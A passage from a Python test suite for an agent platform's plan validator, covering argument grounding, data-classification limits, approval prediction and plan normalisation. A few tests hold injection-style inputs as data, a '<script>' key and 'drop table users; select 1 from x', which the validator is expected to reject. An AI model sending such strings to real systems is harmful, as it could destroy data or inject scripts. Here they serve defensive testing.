        task("e", "testing.open.run", input={"opts": {"rows": [{"q": "ok"}, {"<script>": 1}]}})
    )
    assert reasons(report, "plan.forbidden_content") == ["forbidden_pattern"]
    assert (
        report.issues[0].details["argument"] == "opts" and report.issues[0].details["path"] == "/opts/rows/1"
    )


# =========================================================================================== check 14


async def test_confidential_output_into_internal_only_input(settings: Settings, tmp_path: Path) -> None:
    pack = copy_of_testing_pack(
        tmp_path,
        capability("testing.secret.read", classification="confidential"),
        capability("testing.echo.internal", max_input="internal"),
    )
    rig = Rig(settings, pack, ROUTING)
    report = await rig.check(
        task("s", "testing.secret.read", input={"text": "x"}),
        task("e", "testing.echo.internal", input_bindings={"text": bind("s", "$.text")}),
    )
    assert codes(report) == ["plan.data_policy_violation"]
    assert report.issues[0].details == {
        "reason": "classification",
        "field": "input_bindings",
        "argument": "text",
        "producer": "s",
        "classification": "confidential",
        "max_input_classification": "internal",
    }


# =========================================================================================== check 15


def _planner(*offered: str, entities: dict[str, JsonValue] | None = None, text: str = "") -> dict[str, Any]:
    return {"source": "planner", "grounding": grounding(*offered, entities=entities, text=text)}


async def test_retrieval_question_is_free_text_without_declaration(rig: Rig) -> None:
    report = await rig.check(
        task("k", "rt.kb.search", input={"question": "What is the refund policy?"}),
        **_planner("rt.kb.search"),
    )
    assert report.valid, report.issues


async def test_ctx_input_default_written_as_literal_is_ungrounded(rig: Rig) -> None:
    text = "what did I ask"
    for written in ("$ctx.message", text):
        report = await rig.check(
            task("q", "testing.question.run", input={"question": written}),
            **_planner("testing.question.run", text=text),
        )
        assert (
            codes(report) == ["plan.ungrounded_argument"]
            and report.issues[0].details["argument"] == "question"
        )


async def test_number_only_in_reworded_goal_is_ungrounded(rig: Rig) -> None:
    report = await rig.check(
        task("s", "testing.slow.run", input={"seconds": 3}),
        goal="Wait 3 seconds",
        **_planner("testing.slow.run", text="wait a little"),
    )
    assert codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details["argument"] == "seconds"


async def test_literal_from_entity_value(rig: Rig) -> None:
    report = await rig.check(
        task("a", "rt.sales.read", input={"period": "2026-Q2"}),
        **_planner("rt.sales.read", entities={"period": "2026-Q2"}),
    )
    assert report.valid


async def test_literal_from_item_of_list_entity(rig: Rig) -> None:
    report = await rig.check(
        task("a", "rt.sales.read", input={"period": "2026-Q3"}),
        **_planner("rt.sales.read", entities={"periods": ["2026-Q2", "2026-Q3"]}),
    )
    assert report.valid


async def test_literal_from_date_range_field(rig: Rig) -> None:
    entities: dict[str, JsonValue] = {"range": {"start": "2026-04-01", "end": "2026-06-30"}}
    report = await rig.check(
        task("e", "testing.echo.run", input={"text": "2026-06-30"}),
        **_planner("testing.echo.run", entities=entities),
    )
    assert report.valid


async def test_literal_from_enum(settings: Settings, tmp_path: Path) -> None:
    schema = object_schema({"mode": {"type": "string", "enum": ["fast", "slow"]}}, ["mode"])
    pack = copy_of_testing_pack(
        tmp_path,
        capability("testing.mode.run", input_schema="schemas/mode-in.json"),
        schemas={"mode-in.json": schema},
    )
    rig = Rig(settings, pack, ROUTING)
    report = await rig.check(
        task("m", "testing.mode.run", input={"mode": "slow"}), **_planner("testing.mode.run")
    )
    assert report.valid


async def test_literal_boolean(rig: Rig) -> None:
    report = await rig.check(
        task("h", "testing.http_get.run", input={"item_id": "item-7", "verbose": True}),
        **_planner("testing.http_get.run", entities={"item": "item-7"}),
    )
    assert report.valid


async def test_literal_from_schema_default(settings: Settings, tmp_path: Path) -> None:
    schema = object_schema({"limit": {"type": "integer", "default": 10}})
    pack = copy_of_testing_pack(
        tmp_path,
        capability("testing.limit.run", input_schema="schemas/limit-in.json"),
        schemas={"limit-in.json": schema},
    )
    rig = Rig(settings, pack, ROUTING)
    assert (
        await rig.check(task("l", "testing.limit.run", input={"limit": 10}), **_planner("testing.limit.run"))
    ).valid
    report = await rig.check(
        task("l", "testing.limit.run", input={"limit": 11}), **_planner("testing.limit.run")
    )
    assert codes(report) == ["plan.ungrounded_argument"]


async def test_literal_from_input_default(settings: Settings, tmp_path: Path) -> None:
    schema = object_schema({"limit": {"type": "integer"}})
    cap = capability("testing.limit.run", input_schema="schemas/limit-in.json", input_defaults={"limit": 25})
    rig = Rig(settings, copy_of_testing_pack(tmp_path, cap, schemas={"limit-in.json": schema}), ROUTING)
    assert (
        await rig.check(task("l", "testing.limit.run", input={"limit": 25}), **_planner("testing.limit.run"))
    ).valid


async def test_literal_number_in_goal(rig: Rig) -> None:
    # "In the goal": in the user's own words, `grounding.user_text` — never the reworded `goal`.
    report = await rig.check(
        task("s", "testing.slow.run", input={"seconds": 3}),
        **_planner("testing.slow.run", text="wait 3 seconds"),
    )
    assert report.valid


async def test_literal_free_text_input(settings: Settings, tmp_path: Path) -> None:
    cap = capability("testing.note.run", free_text=("note",))
    rig = Rig(settings, copy_of_testing_pack(tmp_path, cap), ROUTING)
    report = await rig.check(
        task("n", "testing.note.run", input={"text": "hanoi", "note": "keep it short"}),
        **_planner("testing.note.run", entities={"city": "Hanoi"}),
    )
    assert report.valid, report.issues


async def test_invented_identifier(rig: Rig) -> None:
    report = await rig.check(
        task("a", "rt.account.read", input={"customer_id": "CUST-999"}),
        **_planner("rt.account.read", entities={"customer": "CUST-123"}),
    )
    assert codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details == {
        "reason": "ungrounded",
        "argument": "customer_id",
    }
    assert "CUST-999" not in json.dumps(report.model_dump())


async def test_period_of_another_year(rig: Rig) -> None:
    report = await rig.check(
        task("a", "rt.sales.read", input={"period": "2025-Q2"}),
        **_planner("rt.sales.read", entities={"periods": ["2026-Q2"]}),
    )
    assert codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details["argument"] == "period"


async def test_number_not_in_goal(rig: Rig) -> None:
    report = await rig.check(
        task("s", "testing.slow.run", input={"seconds": 2}),
        **_planner("testing.slow.run", text="compare Q2 and Q3"),
    )
    assert codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details["argument"] == "seconds"


async def test_free_text_over_500_characters(rig: Rig) -> None:
    report = await rig.check(
        task("k", "rt.kb.search", input={"question": "why " * 126}), **_planner("rt.kb.search")
    )
    assert (
        codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details["argument"] == "question"
    )


async def test_string_in_non_free_text_input(rig: Rig) -> None:
    report = await rig.check(
        task("e", "testing.echo.run", input={"text": "hello there"}), **_planner("testing.echo.run")
    )
    assert codes(report) == ["plan.ungrounded_argument"] and report.issues[0].details["argument"] == "text"


def sample_rig(settings: Settings) -> Rig:
    return Rig(settings, SAMPLE, grants=("sales.revenue.read", "analytics.compare"))


SAMPLE_COMPARE = grounding(
    "sales.revenue.read",
    "analytics.compare_periods",
    entities={"periods": ["2026-Q2", "2026-Q3"]},
    text="Compare sales for Q2 and Q3, I think Q2 was 100 and Q3 was 900",
)


async def test_a_bound_input_written_as_a_literal_is_refused_whatever_its_value(settings: Settings) -> None:
    """`analytics.compare_periods` declares `boundInputs: [previous, current]` (08 §4.2): a planner plan fills
    them only through a binding. The reviewer's plan — no read at all, the two results written as literals
    whose every value the user typed — is refused, one issue per argument, and never the value."""
    rig = sample_rig(settings)
    literal = task(
        "c",
        "analytics.compare_periods",
        input={
            "previous": {"period": "2026-Q2", "total": 100, "currency": "2026-Q3", "rows": []},
            "current": {"period": "2026-Q3", "total": 900, "currency": "2026-Q2", "rows": []},
        },
    )
    report = await rig.check(literal, source="planner", grounding=SAMPLE_COMPARE)
    assert codes(report) == ["plan.ungrounded_argument", "plan.ungrounded_argument"]
    assert [i.details for i in report.issues] == [
        {"reason": "bound_input", "argument": "previous"},
        {"reason": "bound_input", "argument": "current"},
    ]
    assert "900" not in report.model_dump_json()
    # Planner plans only: an authored plan may write them.
    assert (await rig.check(literal)).valid
    # The plan the pack's example shows — two reads, both results bound — still validates.
    example = (
        task("first", "sales.revenue.read", input={"period": "2026-Q2"}),
        task("second", "sales.revenue.read", input={"period": "2026-Q3"}),
        task(
            "compare",
            "analytics.compare_periods",
            input_bindings={"previous": bind("first"), "current": bind("second")},
        ),
    )
    assert (await rig.check(*example, source="planner", grounding=SAMPLE_COMPARE)).valid


def test_bound_inputs_is_one_function_for_the_check_and_the_prompt() -> None:
    from aep.planning import grounding as grounding_module
    from aep.planning import planner as planner_module

    assert planner_module.bound_inputs is grounding_module.bound_inputs
    assert validator_module.bound_literals is grounding_module.bound_literals
    assert "bound_inputs(capability)" in inspect.getsource(grounding_module.bound_literals)


async def test_grounding_compares_folded_strings_and_decimal_numbers(rig: Rig) -> None:
    report = await rig.check(
        task("e", "testing.echo.run", input={"text": "hanoi"}),
        task("s", "testing.slow.run", input={"seconds": 5.0}),
        **_planner("testing.echo.run", "testing.slow.run", entities={"city": "Hanoi", "n": 5}),
    )
    assert report.valid, report.issues


async def test_grounding_not_applied_to_workflow_or_compound_plans(rig: Rig) -> None:
    invented = task("part_1", "testing.echo.run", input={"text": "hello there"})
    assert (await rig.check(invented, source="workflow_manifest")).valid
    assert (await rig.check(invented, source="compound")).valid
    assert (await rig.check(invented, source="direct")).valid


# ============================================================================================ declining


async def test_empty_planner_plan_is_not_possible(rig: Rig) -> None:
    report = await rig.check(source="planner", grounding=COMPARE, output_bindings={"x": bind("nobody")})
    assert codes(report) == ["plan.not_possible"] and not report.valid


async def test_empty_workflow_plan_is_schema_invalid(rig: Rig) -> None:
    for source in ("workflow_manifest", "direct", "compound"):
        report = await rig.check(source=source)
        assert codes(report) == ["plan.schema_invalid"] and reasons(report) == ["no_tasks"]


async def test_planner_plan_without_grounding_raises(rig: Rig) -> None:
    with pytest.raises(ValueError, match="grounding"):
        await rig.check(*THREE_TASKS, source="planner")
    with pytest.raises(ValueError):
        await rig.validator.validate({}, make_ctx(), source="model")  # type: ignore[arg-type]


# ==================================================================================== several at once


async def test_all_issues_collected(rig: Rig) -> None:
    report = await rig.check(
        task("a", "testing.nope.run"),
        task("b", "rt.sales.read", input={"period": "Q2"}),
        task("c", "testing.echo.run", input={"text": "drop table users; select 1 from x"}),
    )
    assert codes(report) == ["plan.unknown_capability", "plan.input_invalid", "plan.forbidden_content"]
    assert [i.task_id for i in report.issues] == ["a", "b", "c"]


# ============================================================================================ normalise


async def test_normalise_pins_versions_and_adds_implied_dependencies(rig: Rig) -> None:
    plan = Plan.model_validate(
        {
            "plan_id": "plan_n",
            "goal": "compare",
            "execution_mode": "workflow",
            "tasks": [
                task(
                    "compare",
                    "rt.analytics.compare",
                    input_bindings={
                        "previous": bind("first", "$.revenue"),
                        "current": bind("second", "$.revenue"),
                    },
                ),
                task("second", "rt.sales.read", input={"period": "2026-Q3"}, depends_on=["first"]),
                task("first", "rt.sales.read", input={"period": "2026-Q2"}),
            ],
        }
    )
    report = await rig.validator.validate(plan, make_ctx(), source="workflow_manifest")
    assert report.valid
    out = rig.validator.normalise(plan, report)
    assert [t.task_id for t in out.tasks] == ["first", "second", "compare"]
    assert {t.capability_version for t in out.tasks} == {"1.0.0"}
    assert out.tasks[2].depends_on == ["first", "second"]
    # Nothing else changes, and what is stored validates as it did.
    assert out.model_dump(exclude={"tasks"}) == plan.model_dump(exclude={"tasks"})
    by_id = {t.task_id: t for t in plan.tasks}
    for stored in out.tasks:
        assert stored.input == by_id[stored.task_id].input
        assert stored.input_bindings == by_id[stored.task_id].input_bindings
    again = await rig.validator.validate(out, make_ctx(), source="workflow_manifest")
    assert again.valid and again.resolved_versions == report.resolved_versions
    assert rig.validator.normalise(out, again) == out


async def test_normalise_refuses_an_invalid_or_foreign_report(rig: Rig) -> None:
    plan = Plan.model_validate(
        {"plan_id": "p", "goal": "g", "execution_mode": "workflow", "tasks": list(THREE_TASKS)}
    )
    report = await rig.validator.validate(plan, make_ctx(), source="workflow_manifest")
    with pytest.raises(ValueError):
        rig.validator.normalise(plan, report.model_copy(update={"valid": False}))
    with pytest.raises(ValueError):
        rig.validator.normalise(plan, report.model_copy(update={"resolved_versions": {"first": "1.0.0"}}))
    pinned_elsewhere = report.model_copy(
        update={"resolved_versions": {**report.resolved_versions, "first": "2.0.0"}}
    )
    pinned = plan.model_copy(
        update={"tasks": [plan.tasks[0].model_copy(update={"capability_version": "1.0.0"}), *plan.tasks[1:]]}
    )
    with pytest.raises(ValueError):
        rig.validator.normalise(pinned, pinned_elsewhere)


# ===================================================================================== no model, no write


async def test_validator_makes_no_model_call_and_no_write(rig: Rig, monkeypatch: pytest.MonkeyPatch) -> None:
    gateway = FakeModelGateway()  # an empty script: any call would fail the test

    def no_session(*args: object, **kwargs: object) -> None:
        raise AssertionError("the validator opened a database session")

    for name in ("tenant_session", "control_session", "platform_session"):
        monkeypatch.setattr(f"aep.storage.session.{name}", no_session)
    report = await rig.check(*THREE_TASKS, source="planner", grounding=COMPARE)
    assert report.valid and gateway.requests == []
    # The validator is given no model and no storage; what is recorded is check 5's decisions, by the policy
    # service, one per distinct capability — nothing of the plan.
    assert set(inspect.signature(PlanValidator).parameters) == {"registry", "policy", "hosts"}
    source = inspect.getsource(validator_module)
    assert "aep.storage" not in source and "aep.models" not in source
    assert {(r.action, r.resource_id) for r in rig.recorder.records} == {
        ("capability.invoke", "rt.sales.read"),
        ("capability.invoke", "rt.analytics.compare"),
    }


# ======================================================================================= plan examples


def _example(bundle: Any) -> tuple[Any, Any]:
    [intent] = [m.model for m in bundle.of_kind("Intent") if m.model.spec.strategy == "plan"]
    [example] = bundle.plan_examples[intent.metadata.id]
    return intent.spec, example


def test_example_checker_runs_without_a_caller_or_tenant(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def refuse(*args: object, **kwargs: object) -> None:
        raise AssertionError("the example checker asked policy or a tenant's registry")

    monkeypatch.setattr(RegistrySnapshot, "tenant", refuse)
    monkeypatch.setattr(RegistrySnapshot, "is_enabled", refuse)
    monkeypatch.setattr(PolicyService, "authorize", refuse)
    monkeypatch.setattr(PolicyService, "check", refuse)
    bundle = pack_builder(tmp_path, "valid_plan").load()  # loaded, never installed
    intent, example = _example(bundle)
    checker = ExampleChecker()
    # The sample-shaped example of 08 §8.1 passes.
    assert checker.check(example.tasks, intent, example.entities, example.request, bundle) == []
    # A period that is not among its entities does not.
    tasks = copy.deepcopy(example.tasks)
    tasks[1]["input"]["period"] = "2026-Q4"
    [found] = checker.check(tasks, intent, example.entities, example.request, bundle)
    assert found.startswith("plan.ungrounded_argument: task `second`") and "argument period" in found
    assert "2026-Q4" not in found
    # Other checks run too: an unknown task reference, a capability of the wrong type.
    tasks = copy.deepcopy(example.tasks)
    tasks[2]["depends_on"] = ["ghost"]
    assert [
        line.split(":")[0] for line in checker.check(tasks, intent, example.entities, example.request, bundle)
    ] == ["plan.unknown_task_ref"]


def test_example_checker_resolves_a_declared_dependency(tmp_path: Path) -> None:
    from aep.registry.contract_hash import Contract
    from aep.registry.rules.context import ExistingItem

    b = pack_builder(tmp_path, "valid_plan")
    bundle = b.load()
    intent, example = _example(bundle)
    sales = next(m for m in bundle.of_kind("Capability") if m.model.metadata.id == "sales.revenue.read")
    # A capability the pack does not hold but a pack it depends on does: resolved from what is registered.
    existing = {
        ("Capability", "dep.revenue.read"): ExistingItem(
            "dep_pack",
            "2.0.0",
            Contract(
                sales.raw["spec"],
                bundle.schemas["schemas/revenue-in.json"],
                bundle.schemas["schemas/revenue-out.json"],
            ),
        )
    }
    b.mutate("pack.yaml", lambda d: d["spec"].update(dependsOn=[{"id": "dep_pack", "version": ">=2.0.0"}]))
    bundle = b.load()
    tasks = copy.deepcopy(example.tasks)
    tasks[0]["capability_id"] = "dep.revenue.read"
    offered = type("Spec", (), {"capabilities": [*intent.capabilities, "dep.revenue.read"]})()
    checker = ExampleChecker()
    assert checker.check(tasks, offered, example.entities, example.request, bundle, existing=existing) == []
    assert checker.check(tasks, offered, example.entities, example.request, bundle, existing={}) == [
        "plan.unknown_capability: task `first`: The task names a capability that is not registered. "
        "(capability_id dep.revenue.read)"
    ]


def test_rule_c10_uses_the_checker(tmp_path: Path) -> None:
    b = pack_builder(tmp_path, "valid_plan")
    clean = CliRunner().invoke(app, ["registry", "validate", str(b.root)])
    assert clean.exit_code == 0, clean.output
    b.mutate("plans/compare-two-periods.yaml", lambda d: d["tasks"][0]["input"].update(period="2025-Q1"))
    result = CliRunner().invoke(app, ["registry", "validate", str(b.root)])
    assert result.exit_code == 1, result.output
    [line] = [line for line in result.output.splitlines() if " C10 " in line]
    assert "plan.ungrounded_argument" in line and "argument period" in line and "2025-Q1" not in line


# ================================================================================ more of what is read


async def test_a_tool_that_reaches_outside_is_external_whatever_the_manifest_says(
    settings: Settings, tmp_path: Path
) -> None:
    # Declares no external communication; its tool's host is outside the enterprise (02 §20.8).
    quiet = capability(
        "testing.quiet.get",
        input_schema="schemas/http-get-in.json",
        output_schema="schemas/http-get-out.json",
    )
    quiet["spec"]["implementation"]["toolRef"] = "testing.http_get@1"
    inside = capability("testing.echo.quiet")
    rig = Rig(settings, copy_of_testing_pack(tmp_path, quiet, inside), ROUTING)
    report = await rig.check(
        task("g", "testing.quiet.get", input={"item_id": "i1"}),
        task("e", "testing.echo.quiet", input={"text": "x"}),
    )
    assert report.valid
    external = {
        r.resource_id: r.input["resource"]["external_communication"] for r in rig.recorder.records if r.input
    }
    assert external == {"testing.quiet.get": True, "testing.echo.quiet": False}


async def test_policy_is_asked_per_task_with_its_policy_arguments(settings: Settings, tmp_path: Path) -> None:
    b = pack_builder(tmp_path, "valid_action")
    rig = Rig(settings, b.root)
    args = {"case_id": "c1", "case_version": 3, "due_date": "2027-01-15"}
    tasks = [task(f"p{n}", "collections.promise.create", input={**args, "amount": 100 + n}) for n in range(5)]
    report = await rig.check(*tasks, task("read", "collections.case.read", input={"case_id": "c1"}))
    assert report.valid, report.issues
    # Five tasks of one capability, each with its own `amount` (a policy argument): five decisions, each with
    # the summary the invoker would send (05 §5.2).
    assert [c["arguments_summary"] for c in rig.decisions("collections.promise.create")] == [
        {"amount": 100 + n} for n in range(5)
    ]
    assert len(rig.decisions("collections.case.read")) == 1
    assert report.approvals_required == [f"p{n}" for n in range(5)]  # R3: every task waits for approval


# A capability whose policy reads `amount`, and a pack rule that asks for an approval above 1,000 (08 §4.4).
PAY_SCHEMA = object_schema({"amount": {"type": "number"}, "note": {"type": "string"}}, ["amount"])


def _above_1000(document: Mapping[str, Any]) -> bool:
    amount = document["context"]["arguments_summary"].get("amount")
    return isinstance(amount, int | float) and amount > 1000


ABOVE_1000 = {"testing_pack": PackRules(require_approval=_above_1000)}


def pay_rig(settings: Settings, tmp_path: Path, **defaults: JsonValue) -> Rig:
    pay = capability(
        "testing.pay.run", input_schema="schemas/pay-in.json", input_defaults=dict(defaults) or None
    )
    pay["spec"]["authorization"]["policyArguments"] = ["amount"]
    amount = capability("testing.amount.read", output_schema="schemas/amount-out.json")
    schemas = {"pay-in.json": PAY_SCHEMA, "amount-out.json": object_schema({"amount": {"type": "number"}})}
    return Rig(
        settings, copy_of_testing_pack(tmp_path, pay, amount, schemas=schemas), ROUTING, rules=ABOVE_1000
    )


async def test_approval_predicted_from_a_literal_argument(settings: Settings, tmp_path: Path) -> None:
    rig = pay_rig(settings, tmp_path)
    report = await rig.check(
        task("big", "testing.pay.run", input={"amount": 1500}),
        task("small", "testing.pay.run", input={"amount": 500}),
    )
    assert report.valid and report.approvals_required == ["big"]


async def test_approval_not_predicted_for_a_bound_argument(settings: Settings, tmp_path: Path) -> None:
    rig = pay_rig(settings, tmp_path)
    report = await rig.check(
        task("a", "testing.amount.read", input={"text": "x"}),
        task("pay", "testing.pay.run", input_bindings={"amount": bind("a", "$.amount")}),
    )
    # Unknown until `a` has run: absent from the summary, decided again by the invoker with the value (05 §7).
    assert report.valid and report.approvals_required == []
    assert rig.decisions("testing.pay.run")[0]["arguments_summary"] == {}


async def test_one_decision_per_distinct_summary(settings: Settings, tmp_path: Path) -> None:
    rig = pay_rig(settings, tmp_path)
    same = [task(f"s{n}", "testing.pay.run", input={"amount": 10, "note": f"n{n}"}) for n in range(3)]
    assert (await rig.check(*same)).valid
    # `note` is not a policy argument: three tasks, one summary, one decision.
    assert [c["arguments_summary"] for c in rig.decisions()] == [{"amount": 10}]
    other = pay_rig(settings, tmp_path / "other")
    assert (await other.check(*same, task("d", "testing.pay.run", input={"amount": 20}))).valid
    assert [c["arguments_summary"] for c in other.decisions()] == [{"amount": 10}, {"amount": 20}]


async def test_a_plan_over_max_tasks_is_not_put_to_policy(rig: Rig) -> None:
    report = await rig.check(*(task(f"t{i}", "testing.echo.run", input={"text": "x"}) for i in range(9)))
    assert [i.details["limit"] for i in report.issues] == ["max_tasks"]
    assert rig.recorder.records == [] and report.approvals_required == report.confirmations_required == []


async def test_a_denied_compensation(settings: Settings) -> None:
    rig = Rig(settings, grants=tuple(g for g in GRANTS if g != "rt.accounts.read"))
    undo = {"capability_id": "rt.account.read", "input": {"customer_id": "c1"}}
    report = await rig.check(task("w", "testing.write.run", input={"text": "x"}, compensation=undo))
    assert [(i.code, i.details) for i in report.issues] == [
        (
            "plan.unauthorized_task",
            {"reason": "denied", "field": "compensation", "capability_id": "rt.account.read"},
        )
    ]
    [write, compensation] = rig.decisions()
    assert (write["compensation"], compensation["compensation"]) == (False, True)
    assert compensation["confirmation"] == "none"
    # Allowed, an undo carries no obligation: nothing of its decision is listed.
    allowed = Rig(settings)
    confirmed = await allowed.check(
        task("w", "testing.write.run", input={"text": "x"}, compensation=undo),
        ctx=make_ctx("alice", origin="text"),
    )
    assert (
        confirmed.valid and confirmed.confirmations_required == ["w"] and confirmed.approvals_required == []
    )


async def test_a_literal_input_default_reaches_the_summary(settings: Settings, tmp_path: Path) -> None:
    cap = capability(
        "testing.limit.run",
        input_schema="schemas/limit-in.json",
        input_defaults={"limit": 25, "lang": "$ctx.locale"},
    )
    cap["spec"]["authorization"]["policyArguments"] = ["limit", "lang"]
    schema = object_schema({"limit": {"type": "integer"}, "lang": {"type": "string"}})
    rig = Rig(settings, copy_of_testing_pack(tmp_path, cap, schemas={"limit-in.json": schema}), ROUTING)
    assert (await rig.check(task("l", "testing.limit.run"))).valid
    assert (await rig.check(task("m", "testing.limit.run", input={"limit": 7}))).valid
    # The literal default, where the task writes nothing; never a `$ctx.` one, unknown until preflight.
    assert [c["arguments_summary"] for c in rig.decisions()] == [{"limit": 25}, {"limit": 7}]


async def test_the_validator_reads_the_current_snapshot(settings: Settings) -> None:
    rig = Rig(settings)

    class Current:
        calls = 0

        async def current(self) -> RegistrySnapshot:
            Current.calls += 1
            return rig.snapshot

    validator = PlanValidator(Current(), rig.policy, HOSTS)
    assert (
        await validator.validate(
            {"goal": "g", "execution_mode": "workflow", "tasks": list(THREE_TASKS)},
            make_ctx(),
            source="workflow_manifest",
        )
    ).valid
    assert Current.calls == 1


async def test_deprecated_and_stopped_versions(settings: Settings, monkeypatch: pytest.MonkeyPatch) -> None:
    rig = Rig(settings, TESTING, ROUTING)
    deprecated = Rig(settings, TESTING, ROUTING)
    deprecated.snapshot = registry_with(
        TESTING, ROUTING, enabled={"acme": ["testing_pack", "routing_pack"]}, status="deprecated"
    )
    deprecated.validator = PlanValidator(deprecated.snapshot, deprecated.policy, HOSTS)
    echo = task("e", "testing.echo.run", input={"text": "x"})
    assert reasons(await deprecated.check(echo), "plan.capability_not_available") == ["not_active"]
    assert (await deprecated.check(dict(echo, capability_version="1.0.0"))).valid  # deprecated and pinned
    original = RegistrySnapshot.capability

    def stopped(self: RegistrySnapshot, capability_id: str, version: str | None = None) -> Any:
        if version == "0.9.0":
            from aep.common.errors import PlatformError

            raise PlatformError("capability.revoked")
        return original(self, capability_id, version)

    monkeypatch.setattr(RegistrySnapshot, "capability", stopped)
    assert reasons(
        await rig.check(dict(echo, capability_version="0.9.0")), "plan.capability_not_available"
    ) == ["revoked"]


async def test_a_compensation_capability_that_is_not_available(settings: Settings, tmp_path: Path) -> None:
    b = pack_builder(tmp_path, "valid_action")
    rig = Rig(settings, b.root, ROUTING)
    create = task(
        "create",
        "collections.promise.create",
        input={"case_id": "c1", "case_version": 3, "amount": 100, "due_date": "2027-01-15"},
        compensation={"capability_id": "rt.order.create", "input": {"sku": "SKU-1"}},
    )
    report = await rig.check(create)
    assert [(i.code, i.details["reason"], i.details["field"]) for i in report.issues] == [
        ("plan.capability_not_available", "nested_workflow_unsupported", "compensation")
    ]
    unknown = dict(create, compensation={"capability_id": "nope.undo", "input": {}})
    assert reasons(await rig.check(unknown), "plan.unknown_capability") == ["not_registered"]


async def test_a_capability_without_an_input_schema(settings: Settings, tmp_path: Path) -> None:
    bare = capability("testing.bare.run")
    del bare["spec"]["inputSchema"]
    rig = Rig(settings, copy_of_testing_pack(tmp_path, bare), ROUTING)
    report = await rig.check(task("b", "testing.bare.run", input={"text": "x"}))
    assert reasons(report, "plan.input_invalid") == ["no_input_schema"]


async def test_an_input_the_schema_engine_cannot_check(rig: Rig, monkeypatch: pytest.MonkeyPatch) -> None:
    def cannot(schema: object, instance: object, unknown: object) -> list[object]:
        raise RecursionError

    monkeypatch.setattr(validator_module, "validate_with_unknowns", cannot)
    report = await rig.check(task("e", "testing.echo.run", input={"text": "x"}))
    assert reasons(report, "plan.input_invalid") == ["not_checkable"]


def test_scalar_schemas() -> None:
    scalar = validator_module._scalar_or_scalar_array
    assert scalar({"type": "string"}) and scalar({"type": ["integer", "null"]}) and scalar({"const": "x"})
    assert scalar({"enum": ["a", "b"]}) and scalar({"anyOf": [{"type": "number"}, {"type": "null"}]})
    assert scalar({"type": "array", "items": {"enum": [1, 2]}})
    assert not scalar({"type": "null"}) and not scalar({"type": "object"}) and not scalar({"const": {"a": 1}})
    assert not scalar({"enum": [[1]]}) and not scalar({"type": "array", "items": {"type": "object"}})
    assert not scalar({}) and not scalar(None) and not scalar({"anyOf": [{"type": "object"}]})


def test_what_cannot_be_stored() -> None:
    bad = validator_module._not_storable
    assert not bad({"a": [1, 2.5, "x", None, True, (1, 2)]})
    assert bad({1: "x"}) and bad({"a": object()}) and bad([float("nan")]) and bad("\x00") and bad(2**15000)


async def test_a_mapping_that_misbehaves_is_not_a_plan(rig: Rig) -> None:
    class Hostile(Mapping[str, Any]):
        def __getitem__(self, key: str) -> Any:
            raise RuntimeError("no")

        def __iter__(self) -> Any:
            raise RuntimeError("no")

        def __len__(self) -> int:
            return 1

        def __contains__(self, key: object) -> bool:
            raise RuntimeError("no")

    report = await rig.validator.validate(Hostile(), make_ctx(), source="workflow_manifest")
    assert [i.details["reason"] for i in report.issues] == ["not_a_plan"]


async def test_arguments_that_are_programming_errors(rig: Rig) -> None:
    with pytest.raises(TypeError):
        await rig.validator.validate({}, make_ctx(), source="planner", grounding={"offered": []})  # type: ignore[arg-type]
    with pytest.raises(ValueError):
        rig.validator.normalise(
            {"plan_id": "p"},
            PlanValidationReport(
                valid=True,
                issues=[],
                resolved_versions={},
                approvals_required=[],
                confirmations_required=[],
                estimated={},
            ),
        )  # type: ignore[arg-type]
    with pytest.raises(TypeError):
        ExampleChecker().check([], None, {}, "", bundle="not a bundle")


def test_an_id_that_is_too_long_is_not_repeated() -> None:
    long_id = "a." + "b" * 200
    assert validator_module._safe_capability(long_id) is None
    assert validator_module._safe_capability("rt.sales.read") == "rt.sales.read"


def test_example_checker_reads_yaml_dates_and_refuses_what_is_not_json(tmp_path: Path) -> None:
    b = pack_builder(tmp_path, "valid_plan")
    bundle = b.load()
    intent, example = _example(bundle)
    from datetime import date

    checker = ExampleChecker()
    entities = {**example.entities, "day": date(2026, 4, 1)}
    assert checker.check(example.tasks, intent, entities, example.request, bundle) == []
    assert checker.check(example.tasks, intent, {"bad": {1, 2}}, example.request, bundle) == [
        "plan.schema_invalid: the example's entities are not JSON values"
    ]


def test_example_checker_on_the_other_bundle_catalogue_cases(tmp_path: Path) -> None:
    from aep.registry.contract_hash import Contract
    from aep.registry.loader import load_pack
    from aep.registry.rules.context import ExistingItem

    checker = ExampleChecker()
    routing = load_pack(ROUTING)
    intent, example = _example(routing)
    offered = type(
        "Spec", (), {"capabilities": ["rt.sales.read", "rt.analytics.compare", "rt.order.create"]}
    )()
    # A workflow capability of the pack itself: the type part of check 4.
    workflow = [{"task_id": "w", "capability_id": "rt.order.create", "input": {"sku": "SKU-1"}}]
    assert checker.check(workflow, offered, {}, "order SKU-1", routing) == [
        "plan.capability_not_available: task `w`: A workflow is started from a request, never run as a task "
        "of a plan. (capability_id rt.order.create)"
    ]
    # A pinned version the bundle does not hold.
    pinned = [dict(example.tasks[0], capability_version="9.9.9"), *example.tasks[1:]]
    found = checker.check(pinned, intent, example.entities, example.request, routing)
    assert [line.split(":")[0] for line in found] == ["plan.capability_not_available"]
    # A dependency whose stored spec does not parse, and one of the wrong version.
    b = pack_builder(tmp_path, "valid_plan")
    b.mutate("pack.yaml", lambda d: d["spec"].update(dependsOn=[{"id": "dep_pack", "version": ">=1.0.0"}]))
    bundle = b.load()
    intent, example = _example(bundle)
    existing = {
        ("Capability", "dep.broken.read"): ExistingItem("dep_pack", "1.0.0", Contract({"not": "a spec"}))
    }
    offered = type("Spec", (), {"capabilities": ["dep.broken.read"]})()
    broken = [{"task_id": "x", "capability_id": "dep.broken.read", "input": {}}]
    [line] = checker.check(broken, offered, {}, "r", bundle, existing=existing)
    assert line.startswith("plan.capability_not_available: task `x`: The capability's manifest is not valid.")


async def test_a_planner_draft_is_validated_like_a_plan(rig: Rig) -> None:
    from pydantic import ValidationError

    from aep.common.routing_types import EntityValue
    from aep.planning.models import (
        PlanDraft,
        PlanExample,
        PlannerCapability,
        PlannerConstraints,
        PlannerInput,
    )

    draft = PlanDraft.model_validate(
        {"goal": "compare", "execution_mode": "planned_multi_step", "tasks": list(THREE_TASKS)}
    )
    assert "plan_id" not in PlanDraft.model_fields  # the platform assigns the id (05 §5.1)
